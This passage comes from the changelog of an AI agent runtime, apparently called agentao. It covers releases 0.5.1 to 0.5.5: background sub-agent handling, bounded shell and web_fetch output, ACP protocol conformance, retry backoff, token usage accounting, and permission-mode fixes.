  with `"background_agents": {"auto_wake": false}` in `.agentao/settings.json`.
  Embedded hosts get a documented recipe for the same continuation (host-api,
  *Continuing after a background sub-agent*); the runtime itself still never
  starts a turn.
- `check_background_agent` takes an optional `wait_seconds` (default `0`, at
  most 1800) so a parent that needs a child's result can wait for it once,
  inside the same turn — the path ACP clients need, since they cannot be woken.
  Cancelling the turn ends the wait within half a second without cancelling
  the child; a wait that times out tells the model not to repeat it; a long
  wait reports progress once a minute. The 1800-second bound is provisional
  until checked against an ACP client's own prompt-turn timeout. Ctrl+C during
  a parallel tool batch now cancels the turn before the batch's workers are
  joined, so a waiting tool no longer holds the interrupt for its whole wait.
- `BackgroundTaskStore.list_current()`: this conversation's background tasks
  plus any still running — the scope every listing below now uses. `list()`
  still returns the full history.

### Changed

- `agentao run` no longer offers background sub-agents. Its one-shot process
  could exit while their daemon threads were still running, so background
  work was not reliable there. No migration is needed; foreground sub-agents
  still return within the run. This supersedes the 0.5.1 and 0.5.2 notes that
  a background sub-agent could finish after `agentao run` wrote its envelope:
  a run now has none, so every sub-agent it delegates to is in its `usage`.
- `/agent status`, the `/agents` dashboard and the model's
  `check_background_agent(agent_id='')` list this conversation's background
  sub-agents plus any still running, the same scope as the status bar. They
  listed every task ever recorded for the project, and the model's listing
  called that "this session" — so in a new session the model saw the previous
  run's agents, reclassified `failed`, as if it had launched them. Add `--all`
  (`/agent status --all`, `/agents --all`) for the full history; an agent from
  an earlier conversation is still readable by its ID.
- `.agentao/background_tasks.json` no longer grows without bound: at startup
  and at each launch, finished records from earlier conversations and runs
  beyond the newest 50 are dropped. The current conversation's records and any
  still running are never dropped. Before, only `/agent delete` removed one.

### Fixed

- Background sub-agent launch guidance now tells the parent to continue other
  work or end its turn instead of waiting with shell sleeps or repeated status
  checks; if the turn cannot continue without the result, it names a single
  `check_background_agent(..., wait_seconds=N)` call. In the session that
  prompted this, the parent's third identical `sleep 300` tripped the
  doom-loop guard and three finished agents went unread for over two hours.
- The CLI status bar no longer shows background sub-agents from earlier
  conversations. A task finished before `/new`, `/clear` or a resume stayed on
  the bar, and a fresh CLI showed every task recorded in
  `.agentao/background_tasks.json` — those cut off by the previous exit as
  failed. The bar now shows this conversation's tasks plus any still running,
  and no longer reads that file once a second.

---

## [0.5.5] — 2026-09-24

### Added

- **Host-visible fields and parameters that came with this release's fixes**
  (each is described under Fixed): `ShellResult.stdout_omitted_bytes` /
  `stderr_omitted_bytes` / `stdout_omitted_at` / `stderr_omitted_at` (all
  default `0`); `guarded_get` / `guarded_get_async` `max_body_bytes=`, with
  `agentao.security.ResponseTooLargeError` and the
  `agentao.security.url_policy.read_capped` / `aread_capped` readers; and
  `MemoryManager.archive_session(session_id=)`.

### Fixed

- **A rejected confirmation no longer advances a sub-agent's turn label.**
  After the user rejects a call, `ToolRunner` emits a `TURN_START` that only
  resets the spinner; a foreground sub-agent's `[agent n/N]` counter counted
  it as a turn, so the rejected call itself was retitled `n+1` at its
  `TOOL_START`, every later turn stayed one ahead, and repeated rejections
  could push the label past `N`. That `TURN_START` now carries
  `display_reset: True`, and the counter skips it. Display only — the real
  iteration limit was never affected.

- **ACP: a permission request now names a tool call the client has already
  seen.** `session/request_permission` minted its own `call_<uuid>` and was
  sent before any `tool_call`, so a client saw a prompt for a call it had
  never been told about, followed by a second, unrelated call under the
  runtime id. The runtime's `TOOL_CONFIRMATION` now carries `call_id`; the ACP
  transport opens the call's `tool_call` (status `pending`, diff included)
  from it, the request reuses that id, and the call's `TOOL_START` becomes a
  `tool_call_update` (title and content restated, status left `pending`,
  since a rejected call gets one too) rather than a second `tool_call`. A
  foreground sub-agent forwards its confirmation under the same
  `[agent n/N]` label as its `TOOL_START`. Same order as the ACP reference
  adapter and gemini-cli (#29439); `Transport.confirm_tool` is unchanged.

- **A shell `working_directory` the OS will not stat is refused, not raised.**
  `Path.is_dir()` answers False only for the errors pathlib ignores (not
  found, not a directory); a parent without search permission (`EACCES`) or a
  name longer than the OS allows (`ENAMETOOLONG`, or on Windows a `ValueError`
  raised already while resolving the path) came out of `ShellTool.execute`, and the executor reported it as
  `Error executing run_shell_command: …` with the whole path in it. The tool
  now answers `Error: working_directory '…' cannot be used: <reason>.`, and
  both refusals echo at most 2,000 characters of the path.

- **A shell command's output is held as a bounded head and tail, not whole,
  and the model sees both ends.** `LocalShellExecutor.run` kept every byte of
  stdout and stderr until the child exited, and the tool then showed the model
  the last 40,000 characters of it: a command printing 400 MB peaked at about
  1 GB RSS (about 45 MB now). Each stream now keeps its first and last 512 KiB,
  1 MiB a stream and so up to 2 MiB a command (codex keeps 1 MiB of one merged
  transcript, split the same way), and counts what it dropped between; output
  up to that size is unchanged. What the model sees of a long stream is
  now its start and its end — a fifth from the start, the rest from the end,
  the result layer's own split — rather than the end alone, so a compiler's
  first error is no longer cut away in favour of its last. A gap is marked
  where it is, `[... N bytes of output not kept ...]`, inside the stream it
  belongs to, on the timeout path too. A PowerShell CLIXML stream with a gap is
  shown raw rather than unwrapped, since the scan would join the elements on
  either side of the hole into one message — so CLIXML stderr over 1 MiB, which
  was unwrapped at any size before, now reaches the model as raw XML. For hosts: `ShellResult` gains
  `stdout_omitted_bytes` / `stderr_omitted_bytes` and `stdout_omitted_at` /
  `stderr_omitted_at` (all default `0`); an offset of `0` means the front was
  dropped, so a tail-only executor sets only the count, and one that keeps
  everything needs no change.

- **Every shell result stays within 40,000 characters, and is no longer saved
  as its own "Full output".** The tool cut each stream to 40,000 characters and
  then added the `STDOUT:` / `STDERR:` headers, the exit-code line and the
  truncation notice on top, so a large output came back at about 40,070 —
  over the result layer's 40,000 threshold, which saved that already-cut tail
  to `.agentao/tool-outputs/` and told the model it was the command's full
  output. The budget now covers the whole returned string, notices included,
  on every path out of the tool: the timeout path, where the echoed command is
  cut to 2,000 characters before the output is; the background start message,
  which echoed the command whole; and the macOS sandbox hint, which was
  appended after the cap and is now reserved for up front. A last check before
  the tool returns cuts anything else that would pass the cap — a long refusal
  reason, a start error — keeping its head and tail and any sandbox hint whole. A short stream beside a large one is now
  kept whole up to half the budget: the proportional split gave a 50-character
  error next to megabytes of stdout three characters.

- **A shell command that could not be started no longer reads as killed by
  a signal.** `LocalShellExecutor.run` turned a failed `Popen` (a missing
  interpreter, a bad `cwd`) into `returncode=-1` — also what a SIGHUP-killed
  child reports — so the tool answered `Error starting command: …` *and*
  `Signal: 1` for a command that never ran. The foreground face now raises,
  as the background face always did, and the tool reports the failed start
  alone. For hosts: a subclass that called `super().run()` and read `-1`
  as "did not start" now sees the exception instead.

- **`list_available_models` is bounded and does not echo the endpoint's
  reply.** The catalog fetch behind `/model` and ACP `session/list_models`
  ran on the SDK's defaults — 600 s a try, three tries — and its
  `RuntimeError` carried `str(e)`, which for a status error is the response
  body: sent verbatim to an ACP client as the `warning`, and printed through
  Rich markup by the CLI. It now allows 10 s a try and one retry, and the
  message names the failure (`HTTP 403`, a timeout, no connection) with the
  body left to `agentao.log`. ACP no longer prefixes the runtime's message a
  second time, and names any other exception by its type only.

- **`web_fetch` holds a bounded body, for a bounded time.** The fetch went
  through `client.get`, which reads the whole response into memory — at every
  redirect hop, not only the last — and the tool then kept 10,000 characters
  of it. A localhost server sending 300 MB with no `Content-Length` took the
  process to 707 MB RSS; after this change the same fetch stops at the limit
  in 0.1 s at 60 MB. `_HTTP_TIMEOUT_S` is httpx's *per-operation* timeout, so
  a server that kept sending was never cut off either. It was reachable
  without a prompt: the default presets auto-allow `.github.com`, and a
  redirect is re-checked by the SSRF policy, not by the permission rules, so
  a release-asset link is one hop from a file of any size.

  Now every hop is requested as a stream and a redirect's body is released
  unread; the final body is read up to **5 MiB decoded** (a declared
  `Content-Length` over it is refused before any byte, and a compressed body
  is counted after decoding), and the whole chase has a **60 s** ceiling.
  An oversized page returns an error and does not fall back — both
  fallbacks would fetch the same resource again. The Jina fallback reads
  under the same cap and ceiling. The Playwright fallback is not covered:
  its page lives in the browser process.

  For hosts: `guarded_get` / `guarded_get_async` take `max_body_bytes=`
  (default `None`, unbounded as before) and raise the new
  `agentao.security.ResponseTooLargeError` past it; `read_capped` /
  `aread_capped` are the shared readers. Both functions now call
  `client.build_request` + `client.send(stream=True)` instead of
  `client.get`, so a client stand-in that implements only `get` needs those
  two; the returned response still has its body loaded.

- **A Ctrl+C mid-stream keeps what the model had already said.** The
  interactive CLI's Ctrl+C is a `KeyboardInterrupt` raised inside the stream
  read; no adapter catches it, so the half-built response was lost and the
  turn recorded a bare `[Interrupted]`. The next turn's model did not know
  its own half-answer — which the user may have read and be replying to —
  and in markdown mode (the default) the user never saw it either, since
  that mode renders only the returned text. A token cancel (`agentao run`,
  ACP, hosts) already kept it.

  `run_llm_call` now keeps the text the current model call has shown and,
  on a `KeyboardInterrupt` out of the stream, leaves it for the turn's
  interrupt handler, which records `<text>\n\n[Interrupted]` (sanitized like
  any assistant text). It is per call and set only there: a Ctrl+C in the
  tool phase, or with nothing shown yet, still records `[Interrupted]`
  alone, so text already in history is never written twice. `chat()` still
  returns `[Interrupted by user]`, which the `/goal` loop reads as a pause.
  In markdown mode the CLI renders the kept text before that notice.

- **A resumed conversation no longer reads its own summaries back as an
  earlier session's.** Session summaries are written under
  `MemoryManager._session_id`, and the cross-session tail injects every
  summary *not* under that id into `<memory-stable>` as a previous session.
  The id was random per manager and per `archive_session()`, unrelated to
  the conversation's, so after `--resume`, `/sessions resume` or ACP
  `session/load` the conversation's own summaries came back through the tail
  while the same text was already in history as `[Conversation Summary]`.

  `archive_session(session_id=None)` now takes the conversation id, and every
  path that has one passes it: the CLI's `on_session_start` (which a
  launch-time `--resume` goes through) and `/sessions resume`, and ACP
  `session/new` and `session/load`. Summaries are written under the id a
  later resume will adopt. Summaries written before this change stay under
  their random ids, so resuming one of those older sessions still shows the
  duplicate. A host that resumes sessions itself calls
  `agent.memory_manager.archive_session(session_id)`; anything but a
  non-empty string still gives a fresh random id.

- **Compaction honours the turn's cancel.** The summarizer called
  `llm_client.chat()` with no cancellation token, so its retry backoff — up to
  60 s a wait since 0.5.4 — ran to the end after the turn was cancelled. That
  bit whatever cancels through a token: `agentao run` (SIGINT/SIGTERM become
  `token.cancel`), ACP `session/cancel`, and a host's own token. The
  interactive CLI was not affected: its Ctrl+C is a `KeyboardInterrupt` on the
  main thread, which interrupts the sleep directly. The threshold and
  API-overflow entry points now pass the turn's token through
  `CompactionCoordinator.run(cancellation_token=)` to the summarizer's
  `chat()`.

  It also fixes what a cancelled compaction was recorded as. A cancel that
  ends a retry wait makes `chat()` re-raise the provider error, which the
  summarizer turns into an empty summary — and an automatic compaction with an
  empty summary counts as a summarizer failure, so three cancelled turns would
  have opened the circuit breaker and paused automatic compaction.
  `_run_compaction` now reads the token before summarizing (a cancelled turn
  sends no request) and again before the failure count and the commit; a
  cancel raises `AgentCancelledError`, the turn's own cancel, with history
  untouched, nothing written to the memory store and no
  `COMPACTION_SETTLED` — the outcome is the turn's, not the compaction's.
  Manual `/compact` and `Agentao.compact()` run outside a turn and are
  unchanged.

---

## [0.5.4] — 2026-09-23

### Added

- **`EventType.LLM_RETRY`, and the CLI says `⟳ Reconnecting… 1/4`.** A
  retryable provider failure used to leave the spinner sitting silently
  through up to four backoff waits — the retry was written only to
  `agentao.log`. The event is emitted before each wait, with
  `{"retry", "max_retries", "delay_s", "reason"}`; `reason` is
  `status=<code>` or the exception class name, never the provider's message.
  It fires only while nothing has been shown, so it never interleaves with
  `LLM_TEXT`. The source is a new keyword-only `on_retry=` callback on
  `LLMClient.chat()` / `chat_stream()`; a callback that raises is logged and
  ignored, so a display failure cannot cost the request its retry. ACP, the
  SDK transport and replay ignore the event. As codex does
  ("Reconnecting... n/N").

- **`Agentao.set_permission_mode(mode, *, cause="host")`** — the supported way
  for a host to change permission posture, replacing a bare
  `agent.permission_engine.set_mode(...)`. Read-only has **two** switches (the
  engine's preset and `ToolRunner.readonly_mode`), and the engine holds no
  transport by design, so `set_mode` alone moves one of them and emits nothing.
  The new method moves both, returns the previously active mode, and emits
  `READONLY_MODE_CHANGED` then `PERMISSION_MODE_CHANGED`. `engine.set_mode` is
  not deprecated and still works — it remains the right call when configuring an
  engine before construction.

### Changed

- **Model-request retries are bounded by count only; the 60 s wall-clock
  budget is gone.** The budget was measured from before the first attempt, so
  it charged the failed request's own duration to the retries: a request that
  hung until the SDK's read timeout (600 s by default) had spent it by the time
  it failed, and was never retried — which is precisely the failure a retry is
  for. This supersedes the budget 0.4.3 introduced and its release notes list
  as a feature. Retries are now capped by `MAX_RETRY_ATTEMPTS` (5 attempts, 4 retries),
  as codex bounds its own.

  **The backoff is longer, too: 7.5 → 15 → 30 → 60 s** (was 1.5 → 3 → 6 →
  12 s), each plus up to 30% jitter. `BASE_BACKOFF_SECONDS` is 7.5 (was 1.5)
  and `MAX_BACKOFF_SECONDS` 60 (was 30, `Retry-After` included), so the last
  retry waits the full ceiling and the four waits span about two minutes —
  enough to ride out a gateway restart or a network switch, where the old
  ~25 s was not. The cost is on the short end: even a momentary blip now waits
  7.5 s before its first retry. The worst case, with a long `Retry-After` on
  every attempt, is four 60 s waits plus the attempts themselves.
  `MAX_TOTAL_RETRY_SECONDS` is removed from `agentao.llm.client` / `agentao.llm._retry`; a host that patched it has
  nothing left to patch. Because a single wait can now be a minute,
  `LLMClient.chat()` takes a keyword-only `cancellation_token=` and polls it
  during the backoff, as `chat_stream()` already did — and `chat_stream()`
  passes its token through on the Gemini bypass and the
  streaming-unsupported fallback, which both run `chat()` and used to sleep
  out every wait regardless of a cancel.

- **ACP: a file edit is sent as a reviewable diff, and `replace` is finally an
  `edit`.** `replace` and an appending `write_file` now open their `tool_call`
  — and the matching `session/request_permission` — with a
  `{"type":"diff","path","oldText","newText"}` content entry, so a client
  renders the change instead of `"replace"` plus a raw argument dict. An ACP
  `Diff` is a *hunk*, not a whole file (ACP's own reference adapter emits one
  per hunk of a structured patch), so `replace`'s argument pair is exactly the
  shape the field wants. The entry describes what was **requested**, at
  `status: "pending"`; the terminal update says whether it applied.
  `session/load` replays an edit the same way, and the replayed result restates
  the diff beside its text rather than replacing it.

  **A non-append `write_file` deliberately gets no diff.** Its arguments say
  nothing about whether the file exists, and the transport holds no filesystem
  to ask; `oldText: null` would render an overwrite as a creation, all-green, at
  the moment the user approves destroying what was there.

  Alongside it, the tool-name → `kind` table was rebuilt against the registry.
  It had been mapping `edit_file`, `edit`, `read_folder`, `find_files` and
  `search_text` — none of which agentao has ever registered — while `replace`
  and `search_file_content` fell through to `"other"`, so every ACP client was
  told agentao's principal editing tool was unclassified. A test now holds the
  table exhaustive over `BUILTIN_TOOL_NAMES` and validates real emissions
  against the published schema.

  **Contract change** (`docs/schema/host.acp.v1.json` regenerated):
  `AcpToolCallContentEntry` is now a discriminated union over `content` and
  `diff`; `AcpSessionUpdateToolCall` gained an optional `content`; the `kind`
  enum is ACP v1's ten values rather than six. A host that switched on the
  narrower enum or assumed every content entry was text needs updating. This
  closes the `diff` half of `docs/design/acp-server-conformance-review.md` G2
  except for a whole-file `write_file`, which needs a tool-side pre-write
  snapshot; the `locations` half stays deferred with G1.

- **ACP: a turn whose model call failed now answers with a JSON-RPC error**
  instead of `{"stopReason": "end_turn"}` — `-32603`, the turn's own
  `[LLM API error: …]` notice as `message`, and `data: {"reason": "llm_error"}`
  so a client can tell it from any other internal error without matching on
  prose. **This changes the response shape for that case**: a client that read
  a successful result now sees an error.

  ACP v1's `StopReason` is a closed five-member enum with no "the model call
  failed" member, and the spec does not rule on the case
  (`docs/protocol/v1/error.mdx` is still "Documentation coming soon", read at
  `agentclientprotocol/agent-client-protocol@bf6d1ec`, 2026-09-23). Reporting a
  provider outage as `end_turn` told the client the turn ended normally — the
  same turn that makes `agentao run` exit non-zero. `refusal` was never an
  option: it means the agent declined on content grounds. gemini-cli draws the
  same line, turning a stream error into `acp.RequestError` while keeping a
  stream that merely produced nothing as `end_turn`.

  Nothing else moves: `no_output`, `reasoning_only` and `hook_stop` still map
  to `end_turn`, a cancel still wins over a failure, and the turn lock is
  released either way so a provider blip cannot wedge the session. This closes
  the open decision `docs/design/acp-server-conformance-review.md` G3 left in
  0.4.16.

- Read-only mode now allows `activate_skill` and `todo_write`. Both change only
  the current session (the active-skill set, an in-memory checklist), so a
  read-only session, `agentao run --permission-mode read-only` or a read-only
  sub-agent can load a skill and track its steps. `save_memory` is still denied:
  it writes SQLite and outlives the session. Plan mode is unchanged and still
  denies `todo_write` through its own rule. `Tool.is_read_only` now reads "allowed
  in read-only mode": no file writes, no commands, no state outside the session.
  The CLI's injected `update_goal` is the one deliberate exception: it writes the
  goal record (`.agentao/goal.json`), never the user's files.

### Fixed

- **A model request whose connection drops mid-stream is retried.** Before
  the response arrives, both SDKs wrap a transport failure as their own
  `APIConnectionError`, which was always retried. Once the stream is open they
  do not: `openai` 2.x lets the raw `httpx` exception out of the iterator and
  `anthropic` the raw `httpx2` one, and those were classified as permanent — so
  the everyday `RemoteProtocolError: peer closed connection without sending
  complete message body` (a gateway closing an idle SSE body), a `ReadError`
  or a `ReadTimeout` ended the turn even when nothing had been shown. They are
  now retried under the existing policy (backoff, attempt cap, cancellable
  sleep), on all three wires. `LocalProtocolError`,
  `ProxyError` and `UnsupportedProtocol` stay permanent: each says the request
  or the configuration is wrong.

  The same drop can arrive **cleanly**, as a body that just ends. On
  `anthropic-messages` and `openai-responses` the terminal event (a
  `stop_reason`, `response.completed`) is mandatory, so its absence is a
  truncation — and the fragment accumulated so far used to come back as a
  finished response, including a tool call whose arguments stopped mid-JSON,
  which the runtime then executed. It now raises `StreamEndedEarlyError`, which
  is retried, and raises out of `chat()` if every attempt is cut off. Chat
  Completions keeps its reported `finish_reason_reported: False` flag instead,
  since the field is optional in practice there. Both halves follow codex,
  which retries a stream error and a stream closed before
  `response.completed`.

  A cancel is now honoured on the way into every retry, too. The backoff
  sleep checked its deadline before the cancellation token, so a zero delay
  (`Retry-After: 0`) — or a cancel that landed in the wait's last 100 ms
  slice — returned "not cancelled", and the loop sent another request the
  user had already cancelled.

  **Unchanged once text has reached the host**: a retry would show it twice,
  so a mid-stream failure after that still raises (with `.streamed = True`),
  and a truncated stream still returns the partial answer marked unfinished. A
  cancelled stream is never read as a truncation.

- **ACP: a tool call's streamed output is no longer reduced to its last chunk.**
  ACP v1 says a `tool_call_update`'s collections are *overwritten, not extended*
  (the normative schema source states it on three separate fields;
  `agentclientprotocol/agent-client-protocol@bf6d1ec`,
  `agent-client-protocol-schema/src/v1/tool_call.rs:167,252,285`). agentao
  mapped each streamed `TOOL_OUTPUT` chunk to an update carrying that chunk as
  the whole collection, so a conformant client kept only the latest one. A
  failing `run_shell_command` was worse: the terminal update sent `Error: …` as
  the entire collection, erasing the output that said why it failed.

  Each update now restates the whole collection, and an error rides *beside*
  the output rather than instead of it. Two bounds come with it, because
  restating per chunk would be quadratic in the output size: an update goes out
  once every 4 000 accumulated characters (the first chunk always goes, since it
  carries `pending` → `in_progress`), and the client's excerpt is capped at
  16 000 characters kept as head + tail with the elided count between them. The
  cap is on the client's copy only — the model still receives the result through
  `runtime/tool_result_formatter.py`, and replay still records it. Unbounded
  live output is what ACP `terminal/create` is for, and that is the G1
  fs/terminal proxy, still a documented non-goal.

  Two things the accumulation has to survive, because the one tool that streams
  does not stream from one thread: `LocalShellExecutor.run` reads stdout and
  stderr in two daemon threads and calls back from both, so the per-call buffer
  takes a lock (every mutation in it is a read-modify-write); and it joins those
  threads with a *bounded* timeout, so a reader still holding a killed
  grandchild's pipe can deliver a chunk after the tool returned — that chunk is
  now dropped rather than re-opening a call the client already saw `completed`
  and leaving a buffer behind that nothing pops. The lock covers taking a
  snapshot but not writing it, so two flushes can still reach the client out
  of order; the terminal update therefore restates the collection for every
  call that streamed, as the one update ordered after all of them.

- Read-only mode is enforced when only the permission engine's mode is set. ACP
  `session/set_mode` with `modeId: "read-only"`, an embedded host calling
  `permission_engine.set_mode(PermissionMode.READ_ONLY)` and a sub-agent deciding
  with a snapshot of such an engine used to get the engine's empty read-only
  preset and nothing else: `write_file`, `replace` and `run_shell_command` fell
  through to ASK, which the default transport approves, and `save_memory` ran
  without asking. Only the CLI and `agentao run`, which also set the runner's
  flag, blocked them. The runner now reads the engine's mode too.
  **Hosts that set read-only through the engine, check your own tools.** Read-only
  mode denies every tool whose `is_read_only` is `False` *before* the engine is
  consulted, as the CLI always did: a `rules=` `allow`, a custom engine's
  decision, or an ASK the transport would approve no longer runs one. A host
  that used engine-only read-only to block the built-in writes and shell while
  still running its own business tools (`examples/ticket-automation`'s
  `draft_reply` / `send_reply`, `examples/saas-assistant`'s `create_task`) now
  gets every such call denied. Use `workspace-write` with `deny` rules for
  `write_file`, `replace`, `run_shell_command` and `save_memory` instead (user
  rules are evaluated before that preset), or declare `is_read_only` only on a
  tool with no effect outside the session. `docs/guides/embed-for-agents.md`
  §5 carries the same note.

- A permission-mode switch is recorded whichever path made it. ACP
  `session/set_mode` set the engine's preset and emitted no agent event, so a
  replay of an ACP session showed the read-only denials with nothing saying when
  the session became read-only — and, since it never touched the runner's flag,
  a session that had entered read-only by the flag could not be switched out of
  it over ACP. `/mode`, ACP `session/set_mode`, `agentao run --permission-mode`
  and the new `Agentao.set_permission_mode` now all go through one function
  (`runtime/permission_mode.py::apply_permission_mode`), which moves both
  switches and emits `READONLY_MODE_CHANGED` (the flag, only on a real flip)
  then `PERMISSION_MODE_CHANGED` — whose `cause` field names the entry path:
  `"cli"` as before, and now also `"acp"`, `"run"` and `"host"`. `agentao run`
  emits it too, so a replay says which posture the run used. Two CLI switches
  that deliberately bypass `/mode` — answering "2" (yes to all) at the
  confirmation prompt, which escalates the session to full-access, and
  `/plan implement` leaving a read-only posture — went through the engine by
  hand and recorded nothing; they now emit as well, tagged `"cli-allow-all"`
  and `"cli-plan-implement"`. ACP's client-facing
  `current_mode_update` notification is unchanged, including for a non-preset UI
  `modeId` that changes no posture and therefore emits no agent event.
  `/replays show` renders `cause` too — the grouped view shared a branch with
  `readonly_mode_changed` and printed only `previous → current`, so a jump to
  full-access read identically whether it came from `/mode` or from a
  yes-to-all answered at a confirmation prompt.

---

## [0.5.3] — 2026-09-19

A third wire: the OpenAI Responses API, `api_format="openai-responses"`. Nothing
removed, nothing to migrate. Release notes: `docs/releases/v0.5.3.md`.

### Added

- **`api_format="openai-responses"`: the OpenAI Responses API as a third wire.**
  Selected like the other two — `{PROVIDER}_API_FORMAT` or `api_format=`, never
  inferred from a URL or a model name. No new dependency: it is the `openai`
  SDK already in core. History does not change shape; the adapter translates an
  outbound copy into `input` items and folds the event stream back into the
  one response duck-type. What it does:
  - **Stateless on purpose** — `store: false`, no `previous_response_id`.
    agentao's history is the single source of truth (compaction rewrites it,
    `/clear` wipes it, replay replays it), and a server-side conversation would
    diverge from all three.
  - **One history id for the wire's two.** A function call has a `call_id` and
    an item `id`; history keeps `call_id|item_id` and splits it on the way out,
    on the last separator and only when what follows is an item id — an id
    minted on another wire before a provider switch is never split. The item
    id goes back **only beside the reasoning it was produced with** — pi-mono
    records the API refusing an `fc_` id without its `rs_` reasoning item;
    api.openai.com with `store: false` accepted every combination, so this is
    the conservative side, and costs nothing: `call_id` alone pairs the
    output.
  - **Reasoning survives the turn.** Stateless means the provider keeps
    nothing, so a reasoning model's earlier reasoning exists on the next
    request only if it is sent back. Every request asks for
    `reasoning.encrypted_content`; each reasoning item is kept whole on the
    assistant message under a second carrier key, `openai_reasoning_items`,
    and replayed ahead of its turn. An item with no encrypted content is not
    kept — the provider has nothing under that id — and some servers state it
    only in the terminal response, which is read for exactly that. An endpoint
    that rejects the field is asked once more without it, and from then on
    gets neither the field nor the items. A model or provider switch, and a
    session restore, drop the carrier like Anthropic's signed thinking:
    `WIRE_CARRIER_KEYS` is the one tuple both recording and purging read, so a
    carrier cannot be persisted without being purged.
  - **Tools are sent `strict: false`.** Strict is the API's default for a
    function tool, and strict mode rejects a schema that does not require
    every property, which agentao's tools and MCP servers' do not.
  - **A failure inside a 200 stream is raised.** The SDK yields `error` and
    `response.failed` as ordinary events; read only the events one knows and
    the turn ends as an empty, clean-looking answer. `server_error` and
    `rate_limit_exceeded` are retried, a quota code is not.
  - `max_output_tokens` is raised to the API's floor of 16; an `incomplete`
    response is a truncation (`finish_reason="length"`), which the runtime
    already refuses to run tool calls from; `input_tokens` **includes** the
    cached part here and maps to `prompt_tokens` as it stands, with
    `cache_read_tokens` from `input_tokens_details.cached_tokens`.
  - **`/thinking <level>` writes `reasoning.effort` on this wire.** A
    top-level `reasoning_effort` is rejected by this API on every request, so
    the level goes into the `reasoning` object, other keys a host put there
    (`summary`) are left alone, and a `reasoning_effort` carried in across a
    provider switch is removed by the same command. Not validated, as on Chat
    Completions — the scale is the model's. Reasoning *summaries*, the only
    reasoning text this API shows, stay off unless asked for:
    `LLM_EXTRA_BODY='{"reasoning": {"summary": "auto"}}'`.
  - **A session that called tools here can move to Chat Completions and
    back.** The composite id (83 characters) is longer than the 64 OpenAI allows a
    `tool_calls[*].id`, and it is in history, so every request after the
    switch would have been the same 400. The Chat Completions adapter now
    sends a composite id as its `call_id`, in the outbound copy only; two
    calls that share a `call_id` get a hash suffix, so the spelling does not
    depend on the order they appear in. **Only composite ids are
    touched** — any other id goes out byte for byte, whatever its length, and
    a request with none is the same list it was. `/provider` and ACP's
    `provider_resolver` select this wire like the others.
  - An example, `examples/openai-responses-wire/`, with an offline smoke over
    the real SDK; it is in CI's examples matrix.

  Verified against the real SDK over a scripted socket, then on
  api.openai.com (`gpt-6-astra`, `gpt-4.1-mini`) and an Aliyun
  OpenAI-compatible gateway (`deepseek-v4.1-flash`): tool round trips,
  encrypted reasoning carried across three requests, and a switch of the same
  history to Chat Completions all completed. Not observed on either: an
  endpoint rejecting `include`, and an `error` event with a null `code`.
  Details in `docs/design/llm-api-adapters.md`, *Live results*.

- **The cache-write count on the OpenAI wires, where the SDK states one.**
  `openai` 3.x reads `cache_write_tokens` beside `cached_tokens` (and, on the
  Responses API, requires it); it now reaches `cache_creation_tokens` /
  `usage_snapshot()` on both OpenAI wires. On `openai` 2.x, or an endpoint
  that does not state it, the count is 0 as before. `agentao` pins no upper
  bound on `openai`, so a fresh install resolves 3.x: the test suite was run
  on 2.24.0 and 3.16.2.

---

## [0.5.2] — 2026-09-19

Usage accounting, finished: what 0.5.1's notes listed as not yet counted. Nothing removed, nothing
to migrate. Release notes: `docs/releases/v0.5.2.md`.

### Added

- **A terminal `SubagentLifecycleEvent` says what the sub-agent cost.** New
  optional `usage` field — a `SubagentUsage` (exported from `agentao.host`)
  with the four quantities of `agentao run`'s `usage`, under the same names.
  `None` on `spawned` and wherever no sub-agent was built. Additive: the
  `host.events.v1` and replay 1.2 / 1.3 schema snapshots gain the property
  and nothing else changes. A `BackgroundTaskStore` record carries the same
  dict under `usage`; its `tokens` key remains a local estimate of the final
  history's size, which was never usage. Counts are non-negative in the
  schema (`minimum: 0`), not only at the producer.
- **`LLMClient.usage_snapshot()`** returns the four session totals from one
  locked read. Reading the attributes one at a time lets an `add_usage` on
  another thread land between two of them; the sub-agent roll-up reads
  through this.

### Fixed

- **A background sub-agent's usage is settled before anyone is told it
  finished.** 0.5.1 added a sub-agent's requests to its parent's totals from
  the `finally` that closes it; on the background path that runs *after* the
  record is updated and the terminal event is published. A host that read the
  parent's totals from its `completed` handler — or anything reacting to the
  completion notice — saw totals that still left the run out. The roll-up now
  happens first, once, on every terminal path including a run that raised.
  The foreground path already had this order. Still true, and now said in the
  `agentao run` docs: a background sub-agent that outlives the run is not in
  that run's `usage`, which is a snapshot taken when the envelope is written.
- **A stream that fails part-way still counts what the server said it cost.**
  The session totals were added after the stream consumer *returned*, so an
  attempt that raised — an `error` event inside the stream, a dropped
  connection — added nothing, though on the `anthropic-messages` wire
  `message_start` had already stated the whole input count. 0.5.1's notes
  admitted it ("a request that failed mid-stream may go uncounted"). The
  adapter now records usage on its way out either way and `LLMClient` counts
  it in a `finally`, once per attempt: a failed attempt and the retry after it
  are two requests and both count, and an attempt that reported nothing adds
  nothing. `chat()` is a stream on that wire too (the summarizer's path) and
  counts a failed attempt the same way. It is what the server **reported**,
  not a claim about what it billed. The Chat Completions wire is unchanged in
  effect — it states usage only in its last chunk, so a stream that dies
  before it has nothing to keep.
  `LLM_CALL_COMPLETED` on the error path still carries no counts.

---

## [0.5.1] — 2026-09-19

A **stabilisation release** after 0.5.0: usage that accounts for sub-agents and
for cached input, a cancelled task that no longer sends its request, and three
CLI answers that were not true. Nothing removed, nothing to migrate. Release
notes: `docs/releases/v0.5.1.md`.

### Added

- **The token totals say how much of the input was cached.**
  `total_prompt_tokens` is the whole prompt on every wire — what the
  compaction anchor needs, and exactly what makes it useless for cost, since a
  provider bills cache reads and writes at other rates. The counts were
  already on each response; nothing summed them. Now:
  `LLMClient.total_cache_read_tokens` / `total_cache_creation_tokens`;
  `cache_read_tokens` / `cache_creation_tokens` on `agentao run`'s `usage`
  and on `LLM_CALL_COMPLETED` (so on replay too, whose summary shows
  `cached=` / `cache-write=` when stated); and `/status` reads
  `Session: 5,100 prompt (4,000 cached, 200 cache-write) / 40 completion`.
  Read from `cache_read_input_tokens` / `cache_creation_input_tokens` on the
  Anthropic wire and `prompt_tokens_details.cached_tokens` on Chat
  Completions (no cache-write count there); two names for one read are never
  summed. All are parts **of** the prompt count, not additions to it. A
  sub-agent's roll-up carries them. `LLMClient.add_usage()` grows two
  keyword arguments and `reset_usage()` is new. Agentao applies no prices:
  that table is the host's.

- **`examples/anthropic-wire/`** — embedding over Anthropic's native Messages
  API (`api_format="anthropic-messages"`): the one-keyword change, the three
  things that differ on that wire (`base_url` is the API root, thinking depth
  is `output_config.effort`, `temperature` is never sent), and a
